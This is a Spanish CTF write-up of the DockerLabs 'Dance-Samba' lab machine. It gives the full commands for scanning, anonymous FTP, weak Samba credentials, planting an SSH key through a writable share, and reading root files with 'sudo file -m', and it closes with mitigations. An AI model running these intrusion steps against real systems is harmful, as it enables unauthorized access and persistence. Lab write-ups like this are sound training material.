# 🖥️ Dance-Samba — DockerLabs

![Plataforma](https://img.shields.io/badge/Plataforma-DockerLabs-blue)
![Dificultad](https://img.shields.io/badge/Dificultad-Medio-yellow)
![SO](https://img.shields.io/badge/Sistema-Ubuntu%20Linux-red)
![Temática](https://img.shields.io/badge/Tem%C3%A1tica-FTP%20%2F%20Samba-orange)
![Estado](https://img.shields.io/badge/Estado-Resuelta-success)

Write-up de la máquina **Dance-Samba**, publicada en [DockerLabs](https://dockerlabs.es/). El recorrido empieza con un **FTP anónimo** que deja caer una pista sobre un usuario y su contraseña, sigue con un recurso de **Samba escribible** que permite depositar una clave SSH propia para entrar sin credenciales, y termina con una escalada a root abusando de un permiso de `sudo` sobre el binario `file`.

---

## 📑 Tabla de contenidos

1. [Información de la máquina](#1-información-de-la-máquina)
2. [Reconocimiento](#2-reconocimiento)
3. [FTP anónimo](#3-ftp-anónimo)
4. [Enumeración de Samba](#4-enumeración-de-samba)
5. [Acceso inicial — clave SSH vía SMB](#5-acceso-inicial--clave-ssh-vía-smb)
6. [Escalada de privilegios — sudo file](#6-escalada-de-privilegios--sudo-file)
7. [Resumen de la intrusión](#7-resumen-de-la-intrusión)
8. [Resumen de comandos](#8-resumen-de-comandos)
9. [Mitigaciones](#9-mitigaciones)

---

## 1. Información de la máquina

| Campo | Valor |
|---|---|
| Nombre | Dance-Samba |
| Plataforma | DockerLabs |
| Dificultad | Medio |
| Atacante | Kali Linux |
| IP objetivo | `172.17.0.2` |
| Vector principal | FTP anónimo + recurso Samba escribible |
| Escalada | `sudo` sobre `/usr/bin/file` (GTFOBins) |
| Autor del writeup | **Pablo Salgado** |

**Cadena de ataque:**

```
FTP anónimo (pista) → Samba (macarena:donald) → clave SSH subida por SMB → sudo file → root
```

---

## 2. Reconocimiento

Se empieza con un escaneo a todo el rango de puertos TCP:

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2 -oN puertos.txt
```

Y después uno de detección de servicios y versiones sobre los puertos encontrados:

```bash
nmap -sCV -p21,22,139,445 -n -Pn 172.17.0.2
```

![Escaneo de puertos con nmap](screenshots/01-escaneo-puertos.png)

Cuatro puertos abiertos: **FTP** (con acceso anónimo permitido, según el propio script de nmap), **SSH**, y el par **139/445** típico de **Samba**. El propio nombre de la máquina ya adelanta que el recurso compartido por red va a ser la pieza clave.

---

## 3. FTP anónimo

Como el escaneo ya indicaba que el login anónimo está permitido, se entra directamente:

```bash
ftp anonymous@172.17.0.2
```

Dentro hay un único archivo de texto, que se descarga y se lee:

```bash
get nota.txt
cat nota.txt
```

![Acceso FTP anónimo y nota con la pista](screenshots/02-ftp-anonimo.png)

La nota habla de una tal *Macarena* y de su obsesión con "donald". Es una pista bastante directa: probablemente exista un usuario `macarena` cuya contraseña tenga que ver con `donald`.

---

## 4. Enumeración de Samba

Con esa pista en mente, se listan los recursos compartidos por SMB sin autenticar:

```bash
smbclient -L //172.17.0.2/ -N
```

Aparece un recurso llamado `macarena`. Se prueba a entrar usando ese mismo nombre como usuario y `donald` como contraseña:

```bash
smbclient //172.17.0.2/macarena -U macarena%donald
```

Las credenciales funcionan. Dentro del recurso hay un archivo con la flag de usuario, que se descarga y se lee:

```bash
get user.txt
cat user.txt
```

![Login en el recurso SMB y flag de usuario](screenshots/03-smb-flag-usuario.png)

---

## 5. Acceso inicial — clave SSH vía SMB

Antes de seguir enumerando, conviene comprobar algo importante: si el recurso `macarena` permite también **escribir**, no solo leer. Y así es. Eso abre la puerta a conseguir acceso por SSH sin necesidad de fuerza bruta ni de adivinar nada más: basta con depositar una clave pública propia en el `.ssh` del usuario.

Se genera un par de claves SSH nuevo:

```bash
ssh-keygen -f ./id_macarena -N ""
```

Y, aprovechando que el recurso es escribible, se crea la carpeta `.ssh` dentro de él y se sube la clave pública como `authorized_keys`:

```bash
smbclient //172.17.0.2/macarena -U macarena%donald
mkdir .ssh
cd .ssh
put id_macarena.pub authorized_keys
```

Con eso ya es posible autenticarse por SSH usando la clave privada generada, sin necesidad de la contraseña:

```bash
ssh -i ./id_macarena macarena@172.17.0.2
```

![Subida de la clave pública por SMB y acceso por SSH](screenshots/04-acceso-ssh-via-smb.png)

> 💡 **Vía alternativa.** Explorando el sistema aparece un fichero en `/home/secret/hash` con una cadena en Base32; decodificándola (y el resultado, a su vez, en Base64) se obtiene `supersecurepassword`, que resulta ser la contraseña real de `macarena` por SSH. Es un camino más "previsto" para llegar al mismo sitio, pero la vía de la clave pública por el recurso escribible es más directa y no depende de encontrar ese fichero.

---

## 6. Escalada de privilegios — sudo file

Ya dentro como `macarena`, lo primero es revisar los permisos de `sudo`:

```bash
sudo -l
```

El usuario puede ejecutar `/usr/bin/file` como root sin restricciones. Este binario tiene una técnica conocida y documentada en [GTFOBins](https://gtfobins.github.io/gtfobins/file/): con la opción `-m` se le puede indicar un fichero de "magic" propio, y si ese fichero no es válido, `file` filtra su contenido dentro del propio mensaje de error — lo que permite leer archivos a los que `macarena` no tendría acceso directo, incluidos los de `root`.

Se prueba primero sobre la ruta "evidente":

```bash
sudo file -m /root/root.txt
```

El contenido es un señuelo que indica que la flag real está en otro sitio. Se repite la técnica sobre el fichero correcto:

```bash
sudo file -m /root/true_root.txt
```

![Escalada de privilegios con sudo file y flag de root](screenshots/05-escalada-root.png)

🏴 **Root conseguido**, sin necesidad de obtener una shell como root: el permiso de `sudo` sobre `file` basta para leer cualquier archivo del sistema, incluida la flag final.

---

## 7. Resumen de la intrusión

| Fase | Vulnerabilidad | Explotación |
|------|----------------|-------------|
| Reconocimiento | FTP con login anónimo habilitado | Descarga de `nota.txt` con una pista de credenciales |
| Enumeración | Recurso Samba accesible con credenciales débiles | `macarena:donald` sobre el share `macarena` |
| Acceso inicial | Recurso SMB escribible | Subida de clave pública propia como `authorized_keys` → SSH sin contraseña |
| Escalada | `sudo` sin restricciones sobre `file` | Lectura arbitraria de archivos con `sudo file -m` (GTFOBins) |

---

## 8. Resumen de comandos

```bash
# Reconocimiento
nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2 -oN puertos.txt
nmap -sCV -p21,22,139,445 -n -Pn 172.17.0.2

# FTP anónimo
ftp anonymous@172.17.0.2
get nota.txt
cat nota.txt

# Enumeración de Samba
smbclient -L //172.17.0.2/ -N
smbclient //172.17.0.2/macarena -U macarena%donald
get user.txt
cat user.txt

# Acceso inicial vía SMB
ssh-keygen -f ./id_macarena -N ""
smbclient //172.17.0.2/macarena -U macarena%donald
mkdir .ssh
cd .ssh
put id_macarena.pub authorized_keys
ssh -i ./id_macarena macarena@172.17.0.2

# Escalada de privilegios
sudo -l
sudo file -m /root/root.txt
sudo file -m /root/true_root.txt
```

---

## 9. Mitigaciones

- **FTP:** deshabilitar el login anónimo cuando no sea estrictamente necesario, y nunca dejar en el servidor archivos con pistas o credenciales, ni siquiera veladas.
- **Samba:** no permitir escritura en recursos compartidos salvo que sea imprescindible, y revisar siempre los permisos efectivos de cada share, no solo los de lectura.
- **Contraseñas:** evitar contraseñas basadas en nombres propios o referencias personales fáciles de adivinar a partir de una pista.
- **`sudo`:** no conceder permisos sin restricciones sobre binarios con vectores conocidos de abuso como `file` (ver [GTFOBins](https://gtfobins.github.io/)); limitar siempre a los argumentos y rutas estrictamente necesarios.

---

<p align="center">Writeup realizado sobre la máquina <b>Dance-Samba</b> de <a href="https://dockerlabs.es/">DockerLabs</a> 🐳 — por <b>Pablo Salgado</b></p>
